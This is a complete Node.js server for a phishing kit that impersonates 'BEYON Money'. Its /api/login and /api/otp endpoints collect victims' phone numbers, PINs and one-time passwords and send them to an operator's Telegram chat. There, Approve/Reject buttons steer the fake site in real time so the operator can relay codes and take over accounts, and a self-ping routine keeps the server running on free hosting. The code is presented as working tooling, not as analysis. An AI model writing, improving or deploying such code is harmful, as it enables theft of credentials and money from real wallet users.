const express = require('express');
const path = require('path');
const { Telegraf } = require('telegraf');
const https = require('https');
const http = require('http');
const cors = require('cors');
require('dotenv').config();

// ==========================================
// 1. DATABASE (In-Memory)
// ==========================================
const db = new Map();
function getRequest(id) {
  const req = db.get(id) || { status: 'none', step: 0 };
  console.log(`[POLL] Checking ID: ${id} -> Status: ${req.status}`);
  return req;
}
function updateStatus(id, status, step) {
  db.set(id, { status: status, step: step });
  console.log(`🚨 [DB UPDATE] ID: ${id} -> NEW Status: ${status}`);
}

// ==========================================
// 2. TELEGRAM SETUP
// ==========================================
const bot = new Telegraf(process.env.TELEGRAM_BOT_TOKEN);
const esc = (str) => String(str).replace(/[&<>"']/g, (m) => ({
  '&': '&amp;', '<': '&lt;', '>': '&gt;', '"': '&quot;', "'": '&#39;'
}[m]));

const sendTelegramMessage = async (text, extra = {}) => {
  try {
    return await bot.telegram.sendMessage(process.env.TELEGRAM_CHAT_ID, text, { parse_mode: 'HTML', ...extra });
  } catch (error) {
    console.error('\n❌ TELEGRAM ERROR:', error.message);
    throw error;
  }
};

// ==========================================
// 3. EXPRESS SERVER
// ==========================================
const app = express();
app.use(cors()); // Allow all origins to prevent CORS errors on hosting
app.use(express.json());
app.use(express.static(path.join(__dirname, 'public')));

// ---------- Health check (used by self-ping) ----------
app.get('/health', (req, res) => {
  res.status(200).json({
    ok: true,
    uptime: process.uptime(),
    ts: new Date().toISOString()
  });
});

// API: Submit Login
app.post('/api/login', async (req, res) => {
  const { requestId, phone, pin } = req.body;
  console.log(`\n[API] Received LOGIN for ID: ${requestId}`);
  updateStatus(requestId, 'pending_login', 1);

  const message = `
🔐 <b>BEYON Money Login</b>
🆔 ID: <code>${requestId}</code>
📱 Phone: +973 ${esc(phone)}
🔑 PIN: <code>${esc(pin)}</code>
  `;

  const keyboard = {
    inline_keyboard: [[
      { text: '✅ Approve', callback_data: 'LOGIN_OK|' + requestId },
      { text: '❌ Reject', callback_data: 'LOGIN_FAIL|' + requestId }
    ]]
  };

  try {
    await sendTelegramMessage(message, { reply_markup: keyboard });
    res.json({ success: true });
  } catch (err) {
    console.error("Login Send Error:", err);
    res.status(500).json({ error: 'Failed' });
  }
});

// API: Submit OTP
app.post('/api/otp', async (req, res) => {
  const { requestId, otp } = req.body;
  console.log(`\n[API] Received OTP for ID: ${requestId}`);
  updateStatus(requestId, 'pending_otp', 2);

  const message = `
🔢 <b>BEYON Money OTP</b>
🆔 ID: <code>${requestId}</code>
OTP: <code>${esc(otp)}</code>
  `;

  const keyboard = {
    inline_keyboard: [[
      { text: '✅ Approve', callback_data: 'OTP_OK|' + requestId },
      { text: '❌ Reject', callback_data: 'OTP_FAIL|' + requestId }
    ]]
  };

  try {
    await sendTelegramMessage(message, { reply_markup: keyboard });
    res.json({ success: true });
  } catch (err) {
    console.error("OTP Send Error:", err);
    res.status(500).json({ error: 'Failed' });
  }
});

// API: Poll Status
app.get('/api/status/:requestId', (req, res) => {
  res.json(getRequest(req.params.requestId));
});

// ==========================================
// 4. BOT CALLBACK HANDLER
// ==========================================
bot.on('callback_query', async (ctx) => {
  const data = ctx.callbackQuery.data;
  if (!data || !data.includes('|')) return;

  const [action, requestId] = data.split('|');
  console.log(`\n🤖 [TELEGRAM CLICK] Action: ${action}, ID: ${requestId}`);

  try {
    let statusText = '';

    // 1. UPDATE DB FIRST (Instant)
    if (action === 'LOGIN_OK') {
      updateStatus(requestId, 'login_approved', 2);
      statusText = '✅ LOGIN APPROVED';
    }
    else if (action === 'LOGIN_FAIL') {
      updateStatus(requestId, 'login_rejected', 1);
      statusText = '❌ LOGIN REJECTED';
    }
    else if (action === 'OTP_OK') {
      updateStatus(requestId, 'success', 3);
      statusText = '✅ OTP VERIFIED';
    }
    else if (action === 'OTP_FAIL') {
      updateStatus(requestId, 'wrong_otp', 2);
      statusText = '❌ WRONG OTP';
    }

    // 2. Answer Telegram
    await ctx.answerCbQuery('Updated!');

    // 3. Edit message
    try {
      await ctx.editMessageReplyMarkup({ inline_keyboard: [] });
      await ctx.editMessageText(ctx.callbackQuery.message.text + '\n\n<b>Status: ' + statusText + '</b>', { parse_mode: 'HTML' });
    } catch (editError) {
      console.log("Could not edit message, but status was updated.");
    }

  } catch (error) {
    console.error('Error handling callback:', error);
  }
});

// ==========================================
// 5. STARTUP
// ==========================================
const PORT = process.env.PORT || 3000;
app.listen(PORT, () => {
  console.log(`✅ Web server running on port ${PORT}`);
});

let retries = 0;
const maxRetries = 5;

function startBot() {
  console.log(`⏳ Connecting to Telegram...`);
  const agent = new https.Agent({ keepAlive: true });

  bot.launch({
    dropPendingUpdates: true,
    telegram: { agent: agent }
  }).then(() => {
    console.log('✅ Telegram Bot connected!');
  }).catch((err) => {
    console.error('❌ Connection failed:', err.message);
    retries++;
    if (retries < maxRetries) {
      setTimeout(startBot, 3000);
    }
  });
}

setTimeout(startBot, 1000);

// ==========================================
// 6. SELF-PING / KEEP-ALIVE (Render / Railway / Fly.io)
// ==========================================
// Keeps free-tier hosts from sleeping on idle.
// Requires SELF_PING_URL in .env (e.g. https://your-app.onrender.com)
// Optional: SELF_PING_INTERVAL_MS (default 240000 = 4 min)
// ==========================================
function startSelfPing() {
  const targetUrl = process.env.SELF_PING_URL;
  const intervalMs = parseInt(process.env.SELF_PING_INTERVAL_MS || '240000', 10);

  if (!targetUrl) {
    console.log('ℹ️  SELF_PING_URL not set — keep-alive disabled.');
    return;
  }

  const lib = targetUrl.startsWith('https') ? https : http;
  const pingUrl = targetUrl.replace(/\/$/, '') + '/health';

  console.log(`🔁 Self-ping enabled → ${pingUrl} every ${intervalMs / 1000}s`);

  const ping = () => {
    const req = lib.get(pingUrl, { timeout: 15000 }, (res) => {
      res.on('data', () => {});
      res.on('end', () => {
        console.log(`🔁 self-ping OK (${res.statusCode}) @ ${new Date().toISOString()}`);
      });
    });
    req.on('timeout', () => {
      console.warn('⚠️  self-ping timed out');
      req.destroy();
    });
    req.on('error', (err) => {
      console.warn('⚠️  self-ping error:', err.message);
    });
  };

  // First ping after 30s so the app finishes booting
  setTimeout(ping, 30_000);
  setInterval(ping, intervalMs).unref();
}

startSelfPing();

process.once('SIGINT', () => { try { bot.stop('SIGINT'); } catch(e) {} process.exit(0); });
process.once('SIGTERM', () => { try { bot.stop('SIGTERM'); } catch(e) {} process.exit(0); });